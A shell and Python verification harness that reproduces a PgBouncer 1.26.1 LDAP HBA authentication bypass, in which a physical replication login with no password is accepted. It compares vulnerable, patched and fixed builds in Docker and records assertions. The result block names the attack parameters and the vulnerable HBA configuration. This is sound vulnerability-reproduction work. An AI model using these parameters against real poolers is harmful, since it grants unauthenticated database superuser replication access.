#!/bin/sh
# CVE-2026-145679 - PgBouncer LDAP HBA authentication bypass for physical
# replication connections.
#
# Builds the pinned upstream PgBouncer 1.26.1 (vulnerable) and 1.26.2 (fixed)
# plus 1.26.1 with only the one-line upstream fix applied (attribution), puts
# them behind the same LDAP HBA file with the same OpenLDAP/PostgreSQL
# dependencies, and runs the same request matrix against all three.
#
# Writes result.json and exits non-zero unless every assertion holds.
# No host network, no privileged mode, no host mounts, no secrets.
set -u
cd "$(dirname "$0")"

rm -f result.json

# Fixed, filesystem-independent compose project name: the harness may be run
# from a directory whose basename is not a valid compose project name.
COMPOSE_PROJECT_NAME="vulnz7981$(printf '%s' "$PWD" | sha256sum | cut -c1-8)"
export COMPOSE_PROJECT_NAME

WORK="$(mktemp -d "${TMPDIR:-/tmp}/vulnz-7981.XXXXXX")"
cleanup() {
    docker compose down -v --remove-orphans >/dev/null 2>&1 || true
    rm -rf "$WORK"
}
trap cleanup EXIT INT TERM

fail() {
    echo "[-] FAIL: $1" >&2
    python3 - "$1" <<'PY' >result.json
import json, sys
reason = sys.argv[1]
print(json.dumps({
    "poc_id": "vulnz-7981",
    "signal_id": 7981,
    "cve": "CVE-2026-145679",
    "verifier": "verify.sh",
    "checks": [{"name": "harness setup", "status": "fail", "detail": reason}],
    "error": reason,
    "pass": False,
}, indent=2, sort_keys=True))
PY
    exit 1
}

command -v docker >/dev/null 2>&1 || fail "docker is not available"

echo "[*] building pgbouncer_1_26_1, 1.26.1+fix and 1.26.2 images"
docker compose build >"$WORK/build.log" 2>&1 || {
    tail -40 "$WORK/build.log" >&2
    fail "docker compose build failed"
}

echo "[*] starting backend, directory and pooler trio"
docker compose up -d pg ldap pgb-vuln pgb-patched pgb-fixed >"$WORK/up.log" 2>&1 || {
    tail -40 "$WORK/up.log" >&2
    fail "docker compose up failed"
}

echo "[*] running probe matrix"
set +e
timeout 900 docker compose run --rm --no-deps -T client \
    >"$WORK/matrix.jsonl" 2>"$WORK/matrix.err"
MATRIX_RC=$?
set -e
cat "$WORK/matrix.jsonl"
if [ -s "$WORK/matrix.err" ]; then
    echo "--- client stderr ---" >&2
    tail -20 "$WORK/matrix.err" >&2
fi

for svc in pgb-vuln pgb-patched pgb-fixed pg; do
    docker compose logs --no-color "$svc" >"$WORK/$svc.log" 2>&1 || true
done

# Keep the captured evidence with the package.
mkdir -p expected
cp "$WORK/matrix.jsonl" expected/matrix.jsonl
cp "$WORK/pgb-vuln.log" expected/vulnerable.log
cp "$WORK/pgb-patched.log" expected/patched.log
cp "$WORK/pgb-fixed.log" expected/fixed.log

echo "[*] evaluating assertions"
python3 - "$WORK/matrix.jsonl" "$WORK" "$MATRIX_RC" <<'PY' >result.json
import hashlib
import json
import re
import sys

matrix_path, workdir, matrix_rc = sys.argv[1], sys.argv[2], int(sys.argv[3])

cases = {}
with open(matrix_path, encoding="utf-8", errors="replace") as fh:
    for line in fh:
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            obj = json.loads(line)
        except json.JSONDecodeError:
            continue
        if "case" in obj:
            cases[obj["case"]] = obj


def read_log(name):
    try:
        with open(workdir + "/" + name, encoding="utf-8", errors="replace") as fh:
            return fh.read()
    except OSError:
        return ""


vuln_log = read_log("pgb-vuln.log")
patched_log = read_log("pgb-patched.log")
fixed_log = read_log("pgb-fixed.log")


def rows_of(case):
    return cases.get(case, {}).get("rows") or []


def authenticated(case):
    o = cases.get(case, {})
    return o.get("outcome") == "query_ok" and o.get("auth_ok") is True


def replication_denied(case):
    o = cases.get(case, {})
    return (o.get("outcome") == "auth_failed"
            and o.get("auth_ok") is False
            and "authentication failed" in (o.get("error") or ""))


def password_demanded(case):
    o = cases.get(case, {})
    return o.get("outcome") == "password_requested" and o.get("auth_ok") is False


def ldap_rejected(case):
    o = cases.get(case, {})
    return (o.get("outcome") == "auth_failed"
            and o.get("auth_ok") is False
            and "LDAP authentication failed" in (o.get("error") or ""))


vuln_rows = rows_of("vuln_physical_replication_no_password")
systemid = vuln_rows[0][0] if vuln_rows and vuln_rows[0] else None
timeline = vuln_rows[0][1] if vuln_rows and len(vuln_rows[0]) > 1 else None

checks = []


def add(name, passed, detail):
    checks.append({"name": name, "status": "pass" if passed else "fail", "detail": detail})


add("vulnerable 1.26.1: physical replication login with no password is accepted",
    authenticated("vuln_physical_replication_no_password")
    and cases.get("vuln_physical_replication_no_password", {}).get("auth_request") == "ok",
    "outcome=%s auth_request=%s error=%s" % (
        cases.get("vuln_physical_replication_no_password", {}).get("outcome"),
        cases.get("vuln_physical_replication_no_password", {}).get("auth_request"),
        cases.get("vuln_physical_replication_no_password", {}).get("error")))

add("vulnerable 1.26.1: attacker holds a backend walsender session (IDENTIFY_SYSTEM row)",
    bool(systemid) and bool(re.match(r"^[0-9]{15,20}$", str(systemid))) and str(timeline).isdigit(),
    "systemid=%s timeline=%s rows=%d" % (systemid, timeline, len(vuln_rows)))

add("1.26.1 + upstream fix only: same physical replication login is rejected",
    replication_denied("patched_physical_replication_no_password"),
    "outcome=%s error=%s" % (
        cases.get("patched_physical_replication_no_password", {}).get("outcome"),
        cases.get("patched_physical_replication_no_password", {}).get("error")))

add("fixed 1.26.2: same physical replication login is rejected",
    replication_denied("fixed_physical_replication_no_password"),
    "outcome=%s error=%s" % (
        cases.get("fixed_physical_replication_no_password", {}).get("outcome"),
        cases.get("fixed_physical_replication_no_password", {}).get("error")))

add("vulnerable 1.26.1: logical replication still demands a password (scope)",
    password_demanded("vuln_logical_replication_no_password"),
    "outcome=%s auth_request=%s" % (
        cases.get("vuln_logical_replication_no_password", {}).get("outcome"),
        cases.get("vuln_logical_replication_no_password", {}).get("auth_request")))

add("fixed 1.26.2: logical replication still demands a password (scope)",
    password_demanded("fixed_logical_replication_no_password"),
    "outcome=%s auth_request=%s" % (
        cases.get("fixed_logical_replication_no_password", {}).get("outcome"),
        cases.get("fixed_logical_replication_no_password", {}).get("auth_request")))

add("ldap control: valid directory credentials are accepted by all three builds",
    all(authenticated(c) for c in ("vuln_ldap_login", "patched_ldap_login", "fixed_ldap_login")),
    "vuln=%s patched=%s fixed=%s" % (
        cases.get("vuln_ldap_login", {}).get("outcome"),
        cases.get("patched_ldap_login", {}).get("outcome"),
        cases.get("fixed_ldap_login", {}).get("outcome")))

add("ldap control: a wrong directory password is rejected",
    ldap_rejected("vuln_ldap_wrong_password") and ldap_rejected("fixed_ldap_wrong_password"),
    "vuln=%s fixed=%s" % (
        cases.get("vuln_ldap_wrong_password", {}).get("error"),
        cases.get("fixed_ldap_wrong_password", {}).get("error")))

add("normal connection: the auth_file-less user still cannot log in with any password",
    ldap_rejected("vuln_normal_login_unknown_user")
    and ldap_rejected("fixed_normal_login_unknown_user"),
    "vuln=%s fixed=%s" % (
        cases.get("vuln_normal_login_unknown_user", {}).get("error"),
        cases.get("fixed_normal_login_unknown_user", {}).get("error")))

add("vulnerable log: replication login accepted and backend connection opened",
    "login attempt: db=postgres user=postgres tls=no replication=yes" in vuln_log
    and "new connection to server" in vuln_log,
    "log markers present" if "new connection to server" in vuln_log else "log markers missing")

add("fixed log: user is unknown to the pooler and the login is refused",
    "no such user: postgres" in fixed_log and "trust" in fixed_log,
    "no such user + trust rejection" if "no such user: postgres" in fixed_log else "log markers missing")

add("patched log: fix is effective on the otherwise vulnerable 1.26.1 tree",
    "no such user: postgres" in patched_log,
    "no such user + trust rejection" if "no such user: postgres" in patched_log else "log markers missing")

def norm(name):
    o = cases.get(name, {})
    rows = o.get("rows") or []
    return {
        "outcome": o.get("outcome"),
        "auth_ok": bool(o.get("auth_ok")),
        "auth_request": o.get("auth_request"),
        "error": o.get("error"),
        "row_count": len(rows),
        "systemid_numeric": bool(rows and rows[0] and re.match(r"^[0-9]{15,20}$", str(rows[0][0]))),
    }


observations = {name: norm(name) for name in sorted(cases) if not name.startswith("ready_")}
digest_input = json.dumps(observations, sort_keys=True, separators=(",", ":")).encode()
evidence_digest = hashlib.sha256(digest_input).hexdigest()

passed = all(c["status"] == "pass" for c in checks) and matrix_rc == 0

result = {
    "poc_id": "vulnz-7981",
    "signal_id": 7981,
    "signal_uid": "cve:CVE-2026-145679",
    "cve": "CVE-2026-145679",
    "verifier": "verify.sh",
    "product": {
        "name": "PgBouncer",
        "vulnerable": "1.26.1 (tag pgbouncer_1_26_1, commit f03e9bf263d7ccd5d1d152a61811bf3258dd6b87)",
        "patched": "1.26.1 + adefecdfea78f39f3bcd8dd5a944e69b95a9df62 (fix only)",
        "fixed": "1.26.2 (tag pgbouncer_1_26_2, commit b346c7d623d50fd0e681ef4b9fded0da249a2d78)",
    },
    "config": {
        "auth_type": "hba",
        "auth_file": "empty (no user has an entry)",
        "hba": [
            "host all all 0.0.0.0/0 ldap ldapserver=ldap ldapport=1389 ldapprefix=\"uid=\" ldapsuffix=\",dc=example,dc=org\"",
            "host replication all 0.0.0.0/0 trust",
        ],
    },
    "attack": {
        "startup": "user=postgres database=postgres replication=yes",
        "credentials": None,
        "query": "IDENTIFY_SYSTEM",
    },
    "vulnerable": {
        "outcome": cases.get("vuln_physical_replication_no_password", {}).get("outcome"),
        "auth_ok": cases.get("vuln_physical_replication_no_password", {}).get("auth_ok"),
        "authenticated_as": "postgres (backend superuser, absent from auth_file)",
        "systemid": systemid,
        "timeline": timeline,
    },
    "fixed": {
        "outcome": cases.get("fixed_physical_replication_no_password", {}).get("outcome"),
        "auth_ok": cases.get("fixed_physical_replication_no_password", {}).get("auth_ok"),
        "error": cases.get("fixed_physical_replication_no_password", {}).get("error"),
    },
    "patched": {
        "outcome": cases.get("patched_physical_replication_no_password", {}).get("outcome"),
        "auth_ok": cases.get("patched_physical_replication_no_password", {}).get("auth_ok"),
        "error": cases.get("patched_physical_replication_no_password", {}).get("error"),
    },
    "observations": observations,
    "evidence_digest": evidence_digest,
    "checks": checks,
    "matrix_rc": matrix_rc,
    "pass": passed,
}
print(json.dumps(result, indent=2, sort_keys=True))
sys.exit(0 if passed else 1)
PY

rc=$?
if [ "$rc" -eq 0 ]; then
    echo "[+] PASS"
else
    echo "[-] FAIL"
fi
exit "$rc"
